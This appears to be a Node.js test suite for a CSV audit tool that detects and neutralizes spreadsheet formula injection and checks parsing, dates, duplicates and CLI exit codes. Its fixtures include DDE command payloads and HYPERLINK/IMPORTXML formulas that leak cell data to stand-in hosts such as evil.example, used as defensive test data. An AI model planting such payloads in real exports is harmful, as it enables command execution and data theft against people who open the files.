import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';
import {
  CsvParseError,
  KeyColumnNotFoundError,
  auditCsvInputs,
  auditCsvText,
  classifyDateFormat,
  classifyFormulaCell,
  damerauLevenshtein,
  getDemoInputs,
  isFormulaInjection,
  neutralizeFormulaCell,
  parseDelimited,
  sanitizeCsvInputs,
} from '../src/audit.mjs';

const execFileAsync = promisify(execFile);
const __dirname = path.dirname(fileURLToPath(import.meta.url));
const CLI_PATH = path.resolve(__dirname, '../bin/csv-formula-audit.mjs');

async function runCli(args) {
  try {
    const { stdout, stderr } = await execFileAsync(process.execPath, [CLI_PATH, ...args], {
      env: { ...process.env, NO_COLOR: '1' },
    });
    return { code: 0, stdout, stderr };
  } catch (err) {
    return {
      code: typeof err.code === 'number' ? err.code : 1,
      stdout: err.stdout ?? '',
      stderr: err.stderr ?? '',
    };
  }
}

describe('OWASP CSV / Excel formula injection detection & neutralization', () => {
  it('flags =, +, -, @, \\t, and \\r injection payloads with accurate severity & category', () => {
    const dde = classifyFormulaCell("=cmd|' /C calc'!A0");
    assert.equal(dde?.category, 'dde_command');
    assert.equal(dde?.severity, 'critical');
    assert.equal(dde?.trigger, '=');

    const exfil = classifyFormulaCell('=HYPERLINK("https://evil.example/?x="&A2,"Click")');
    assert.equal(exfil?.category, 'external_exfil');
    assert.equal(exfil?.severity, 'high');

    const plusExpr = classifyFormulaCell('+1+1');
    assert.equal(plusExpr?.category, 'formula_eval');
    assert.equal(plusExpr?.trigger, '+');

    const minusDde = classifyFormulaCell("-2+3+cmd|' /C calc'!A0");
    assert.equal(minusDde?.category, 'dde_command');
    assert.equal(minusDde?.severity, 'critical');
    assert.equal(minusDde?.trigger, '-');

    const atSum = classifyFormulaCell('@SUM(A1:A10)');
    assert.equal(atSum?.category, 'formula_eval');
    assert.equal(atSum?.trigger, '@');

    const tabFormula = classifyFormulaCell('\t=IMPORTXML("https://evil.test","//a")');
    assert.equal(tabFormula?.trigger, '\\t');
    assert.equal(tabFormula?.category, 'external_exfil');
    assert.equal(tabFormula?.severity, 'high');

    const crDde = classifyFormulaCell("\r=cmd|' /C calc'!A0");
    assert.equal(crDde?.trigger, '\\r');
    assert.equal(crDde?.category, 'dde_command');
    assert.equal(crDde?.severity, 'critical');

    const bareTab = classifyFormulaCell('\tsuspicious');
    assert.equal(bareTab?.trigger, '\\t');
    assert.equal(bareTab?.category, 'control_prefix');
    assert.equal(bareTab?.severity, 'medium');

    const spaceLead = classifyFormulaCell('  =1+1');
    assert.equal(spaceLead?.category, 'formula_eval');
    assert.equal(spaceLead?.trigger, '=');
  });

  it('does not false-positive on benign signed numbers, currencies, phones, dash placeholders, or neutralized cells', () => {
    const benignValues = [
      '-42.50',
      '-0.5',
      '-.25',
      '-1,234.56',
      '+1250.00',
      '-$1,234.56',
      '- $42.50',
      '+€99.95',
      '-USD 50.00',
      '-12.5%',
      '+3.14e-2',
      '+1-555-234-5678',
      '+44 20 7946 0958',
      '+1 (415) 555-0199',
      '-',
      '--',
      "'=cmd|' /C calc'!A0",
      "'+1+1",
      "'@SUM(1+1)",
      'Plain text with = sign inside',
      'user@example.com',
    ];

    for (const val of benignValues) {
      assert.equal(isFormulaInjection(val), false, `Expected benign value not to trigger: ${val}`);
    }

    // Ensure arithmetic that superficially mimics phone or signed numbers STILL triggers
    assert.equal(isFormulaInjection('+1-2-3'), true);
    assert.equal(isFormulaInjection('-42.50+1'), true);
    assert.equal(isFormulaInjection('-SUM(A1:A2)'), true);
  });

  it('neutralizes payloads with leading apostrophe and leaves safe cells untouched', () => {
    assert.equal(neutralizeFormulaCell("=cmd|' /C calc'!A0"), "'=cmd|' /C calc'!A0");
    assert.equal(neutralizeFormulaCell('+1+1'), "'+1+1");
    assert.equal(neutralizeFormulaCell('\t=1+1'), "'\t=1+1");
    assert.equal(neutralizeFormulaCell('-42.50'), '-42.50');
    assert.equal(neutralizeFormulaCell("'=1+1"), "'=1+1");
    assert.equal(isFormulaInjection(neutralizeFormulaCell("=cmd|' /C calc'!A0")), false);
    assert.equal(isFormulaInjection(neutralizeFormulaCell('\r=1+1')), false);
  });

  it('detects formula injections hidden inside CSV header cells too', () => {
    const csv = '"=HYPERLINK(""https://evil.test"",""id"")",=SUM(A1:A2),amount\n1,2,-42.50\n';
    const report = auditCsvText(csv);
    assert.equal(report.passed, false);
    assert.equal(report.summary.formulaInjectionCount, 2);
    assert.equal(report.findings.formulaInjections[0].isHeader, true);
    assert.equal(report.findings.formulaInjections[0].rowNumber, 0);
    assert.equal(report.findings.formulaInjections[0].category, 'external_exfil');
    assert.equal(report.findings.formulaInjections[1].isHeader, true);
    assert.equal(report.findings.formulaInjections[1].category, 'formula_eval');

    const sanitized = sanitizeCsvInputs([{ fileName: 'hdr.csv', text: csv }]);
    assert.equal(sanitized.cellsNeutralized, 2);
    assert.equal(auditCsvText(sanitized.csv).passed, true);
  });
});

describe('RFC 4180 CSV/TSV parsing, BOM, schema drift, mixed dates, and duplicates', () => {
  it('parses TSV files, multi-line quoted CSV fields, and detects UTF-8 BOM accurately', () => {
    const tsv = '\uFEFFid\tnotes\tamount\n1\t"Line 1\nLine 2"\t-19.95\n2\tClean\t+50.00\n';
    const report = auditCsvText(tsv, { fileName: 'export.tsv' });

    assert.equal(report.files[0].delimiter, '\\t');
    assert.equal(report.files[0].bomDetected, true);
    assert.equal(report.files[0].rowCount, 2);
    assert.equal(report.summary.bomFileCount, 1);
    assert.equal(report.summary.formulaInjectionCount, 0);
    assert.equal(report.passed, false);
  });

  it('throws CsvParseError on unclosed quotes, empty files, or binary/XLSX buffers', () => {
    assert.throws(() => parseDelimited('a,b\n"unterminated,2'), CsvParseError);
    assert.throws(() => parseDelimited('   \n\n'), CsvParseError);
    assert.throws(
      () =>
        parseDelimited('PK\x03\x04fake', {
          fileName: 'book.xlsx',
          rawBuffer: Buffer.from([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00]),
        }),
      CsvParseError,
    );
  });

  it('detects multi-file schema header drift (missing, extra, casing drift, likely renames, reordered)', () => {
    const base = 'email,company,signup_date,amount\na@b.com,Acme,2026-01-01,10.00\n';
    const drifted = 'Email,company_name,signup_date,utm_source\nc@d.com,Beta,2026-01-02,ads\n';
    const reordered = 'amount,signup_date,company,email\n20.00,2026-01-03,Gamma,e@f.com\n';

    const report = auditCsvInputs([
      { fileName: 'base.csv', text: base },
      { fileName: 'drifted.csv', text: drifted },
      { fileName: 'reordered.csv', text: reordered },
    ]);

    assert.equal(report.summary.schemaDriftCount, 2);
    const first = report.findings.schemaDrift[0];
    assert.equal(first.file, 'drifted.csv');
    assert.deepEqual(first.casingOrFormatDrift, [{ baseline: 'email', actual: 'Email' }]);
    assert.deepEqual(first.missingColumns, ['company', 'amount']);
    assert.deepEqual(first.extraColumns, ['company_name', 'utm_source']);
    assert.equal(first.likelyRenames[0].baseline, 'company');
    assert.equal(first.likelyRenames[0].actual, 'company_name');

    const second = report.findings.schemaDrift[1];
    assert.equal(second.file, 'reordered.csv');
    assert.equal(second.reorderedOnly, true);
  });

  it('detects mixed date formats without false positives on consistent or unambiguous DMY columns', () => {
    assert.equal(classifyDateFormat('2026-01-15'), 'YYYY-MM-DD');
    assert.equal(classifyDateFormat('01/22/2026'), 'MM/DD/YYYY');
    assert.equal(classifyDateFormat('22/01/2026'), 'DD/MM/YYYY');
    assert.equal(classifyDateFormat('14-Feb-26'), 'DD-Mon-YY');
    assert.equal(classifyDateFormat('99/99/2026'), null);

    // Consistent DD/MM/YYYY with ambiguous 03/04/2026 should NOT false-positive
    const consistentDmy = [
      'id,created_at',
      '1,25/01/2026',
      '2,03/04/2026',
      '3,19/02/2026',
    ].join('\n');
    const cleanReport = auditCsvText(consistentDmy);
    assert.equal(cleanReport.summary.mixedDateColumnCount, 0);
    assert.equal(cleanReport.passed, true);

    // Mixed YYYY-MM-DD, MM/DD/YYYY, and DD-Mon-YY MUST trigger
    const mixedCsv = [
      'id,signup_date',
      '1,2026-01-15',
      '2,01/22/2026',
      '3,14-Feb-26',
    ].join('\n');
    const mixedReport = auditCsvText(mixedCsv);
    assert.equal(mixedReport.summary.mixedDateColumnCount, 1);
    assert.deepEqual(Object.keys(mixedReport.findings.mixedDateFormats[0].formats).sort(), [
      'DD-Mon-YY',
      'MM/DD/YYYY',
      'YYYY-MM-DD',
    ]);
  });

  it('detects exact and fuzzy duplicate keys while ignoring sequential numeric IDs', () => {
    assert.equal(damerauLevenshtein('alice', 'alcie'), 1);

    const csv = [
      'email,name',
      'alice.chen@acme.io,Alice Chen',
      'ALICE.CHEN@ACME.IO,Alice C.',
      'alcie.chen@acme.io,Alice Typo',
      'alice.chen+promo@acme.io,Alice Alias',
      'bob@gmail.com,Bob',
      'bob@gmial.com,Bob Domain Typo',
      'user1@acme.io,User One',
      'user2@acme.io,User Two',
    ].join('\n');

    const report = auditCsvText(csv, { key: 'email' });
    assert.equal(report.summary.exactDuplicateCount, 1);
    assert.equal(report.findings.duplicates.exactDuplicates[0].key, 'alice.chen@acme.io');

    // Should find 2 fuzzy clusters (alice cluster + bob domain typo), and NOT pair user1/user2
    assert.equal(report.summary.fuzzyDuplicateCount, 2);
    const allFuzzyKeys = report.findings.duplicates.fuzzyDuplicates.flatMap((c) => c.keys);
    assert.ok(allFuzzyKeys.includes('alcie.chen@acme.io'));
    assert.ok(allFuzzyKeys.includes('alice.chen+promo@acme.io'));
    assert.ok(allFuzzyKeys.includes('bob@gmial.com'));
    assert.ok(!allFuzzyKeys.includes('user1@acme.io'));
    assert.ok(!allFuzzyKeys.includes('user2@acme.io'));

    // Missing key column throws KeyColumnNotFoundError
    assert.throws(() => auditCsvText(csv, { key: 'nonexistent_col' }), KeyColumnNotFoundError);
  });

  it('sanitizes formula injections and strips UTF-8 BOM to produce clean RFC 4180 CSV', () => {
    const dirty = [
      '\uFEFFname,formula,quoted_tab,amount',
      'Alice,"=cmd|\' /C calc\'!A0","\t=1+1",-42.50',
      'Bob,+1+1,@SUM(A1:A2),+100.00',
    ].join('\n');

    const before = auditCsvText(dirty);
    assert.equal(before.passed, false);
    assert.equal(before.summary.bomFileCount, 1);
    assert.equal(before.summary.formulaInjectionCount, 4);

    const sanitized = sanitizeCsvInputs([{ fileName: 'dirty.csv', text: dirty }]);
    assert.equal(sanitized.bomStrippedCount, 1);
    assert.equal(sanitized.cellsNeutralized, 4);
    assert.equal(sanitized.csv.startsWith('\uFEFF'), false);
    assert.ok(sanitized.csv.includes('\r\n'));

    const after = auditCsvText(sanitized.csv, { fileName: 'clean.csv' });
    assert.equal(after.passed, true);
    assert.equal(after.summary.totalIssues, 0);
  });
});

describe('CLI integration, --sanitize --out, --json, and strict exit codes (0, 1, 2)', () => {
  it('runs built-in --demo --json and exits with code 1 while catching all showcase issues', async () => {
    const demoCheck = auditCsvInputs(getDemoInputs(), { key: 'email' });
    assert.equal(demoCheck.passed, false);

    const res = await runCli(['--demo', '--json']);
    assert.equal(res.code, 1);
    const parsed = JSON.parse(res.stdout);
    assert.equal(parsed.passed, false);
    assert.equal(parsed.summary.formulaInjectionCount, 4);
    assert.equal(parsed.summary.bomFileCount, 1);
    assert.equal(parsed.summary.schemaDriftCount, 1);
    assert.equal(parsed.summary.mixedDateColumnCount, 1);
    assert.equal(parsed.summary.exactDuplicateCount, 1);
    assert.equal(parsed.summary.fuzzyDuplicateCount, 1);
  });

  it('returns exit 0 on clean CSV, exit 1 on dirty CSV, and exit 0 after --sanitize --out', async () => {
    const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'csv-formula-audit-test-'));
    try {
      const cleanPath = path.join(tmpDir, 'clean.csv');
      const dirtyPath = path.join(tmpDir, 'dirty.csv');
      const outPath = path.join(tmpDir, 'sanitized.csv');

      await fs.writeFile(
        cleanPath,
        'email,amount,signup_date\nalice@acme.io,-42.50,2026-01-15\nbob@acme.io,+120.00,2026-01-16\n',
        'utf8',
      );
      await fs.writeFile(
        dirtyPath,
        '\uFEFFemail,notes,amount\nalice@acme.io,"=HYPERLINK(""https://evil.test"",""x"")",-42.50\nbob@acme.io,+1+1,100.00\n',
        'utf8',
      );

      // 1. Clean CSV -> exit 0
      const cleanRes = await runCli([cleanPath, '--key', 'email', '--json']);
      assert.equal(cleanRes.code, 0);
      assert.equal(JSON.parse(cleanRes.stdout).passed, true);

      // 2. Dirty CSV -> exit 1
      const dirtyRes = await runCli([dirtyPath, '--json']);
      assert.equal(dirtyRes.code, 1);
      const dirtyJson = JSON.parse(dirtyRes.stdout);
      assert.equal(dirtyJson.summary.formulaInjectionCount, 2);
      assert.equal(dirtyJson.summary.bomFileCount, 1);

      // 3. --sanitize --out -> fixes BOM & formulas, writes clean RFC 4180 CSV, exits 0
      const sanRes = await runCli([dirtyPath, '--sanitize', '--out', outPath, '--json']);
      assert.equal(sanRes.code, 0);
      const sanJson = JSON.parse(sanRes.stdout);
      assert.equal(sanJson.sanitized.cellsNeutralized, 2);
      assert.equal(sanJson.sanitized.bomStrippedCount, 1);
      assert.equal(sanJson.sanitized.clean, true);

      // 4. Re-audit the written sanitized file directly -> exit 0
      const verifyRes = await runCli([outPath, '--json']);
      assert.equal(verifyRes.code, 0);
      assert.equal(JSON.parse(verifyRes.stdout).passed, true);

      const rawOut = await fs.readFile(outPath);
      assert.notEqual(rawOut[0], 0xef);
      assert.ok(rawOut.toString('utf8').includes("'+1+1"));
    } finally {
      await fs.rm(tmpDir, { recursive: true, force: true });
    }
  });

  it('returns exit 2 on usage errors, missing files, malformed CSV, and missing --key column', async () => {
    const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'csv-formula-audit-err-'));
    try {
      const badCsv = path.join(tmpDir, 'bad.csv');
      const okCsv = path.join(tmpDir, 'ok.csv');
      await fs.writeFile(badCsv, 'a,b\n"unclosed quote,123\n', 'utf8');
      await fs.writeFile(okCsv, 'id,name\n1,Alice\n', 'utf8');

      assert.equal((await runCli([])).code, 2);
      assert.equal((await runCli(['--unknown-flag'])).code, 2);
      assert.equal((await runCli([okCsv, '--sanitize'])).code, 2);
      assert.equal((await runCli([path.join(tmpDir, 'missing.csv')])).code, 2);
      assert.equal((await runCli([badCsv])).code, 2);
      assert.equal((await runCli([okCsv, '--key', 'email'])).code, 2);
    } finally {
      await fs.rm(tmpDir, { recursive: true, force: true });
    }
  });

  it('detects structural issues (duplicate/empty headers, ragged rows) and handles --delimiter and unfixed hygiene after --sanitize', async () => {
    const structCsv = 'id,email,EMAIL,\n1,a@b.com,c@d.com,ok\n2,e@f.com\n';
    const structReport = auditCsvText(structCsv);
    assert.equal(structReport.passed, false);
    assert.equal(structReport.summary.headerIssueCount, 2);
    assert.equal(structReport.summary.raggedRowCount, 1);

    const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'csv-formula-audit-extra-'));
    try {
      const semiPath = path.join(tmpDir, 'eu.csv');
      const mixedPath = path.join(tmpDir, 'mixed.csv');
      const outPath = path.join(tmpDir, 'mixed.clean.csv');

      await fs.writeFile(semiPath, 'id;amount;signup_date\n1;-42.50;2026-01-15\n2;+10.00;2026-01-16\n', 'utf8');
      await fs.writeFile(
        mixedPath,
        'id,note,signup_date\n1,+1+1,2026-01-15\n2,ok,01/22/2026\n',
        'utf8',
      );

      const semiRes = await runCli([semiPath, '--delimiter', ';', '--json']);
      assert.equal(semiRes.code, 0);
      assert.equal(JSON.parse(semiRes.stdout).files[0].delimiter, ';');

      // Formula is neutralized in outPath, but mixed date format remains -> exit 1 with sanitized metadata
      const mixedRes = await runCli([mixedPath, '--sanitize', '--out', outPath, '--json']);
      assert.equal(mixedRes.code, 1);
      const parsed = JSON.parse(mixedRes.stdout);
      assert.equal(parsed.sanitized.cellsNeutralized, 1);
      assert.equal(parsed.sanitized.remainingIssues, 1);
      assert.equal(parsed.sanitized.clean, false);
    } finally {
      await fs.rm(tmpDir, { recursive: true, force: true });
    }
  });
});
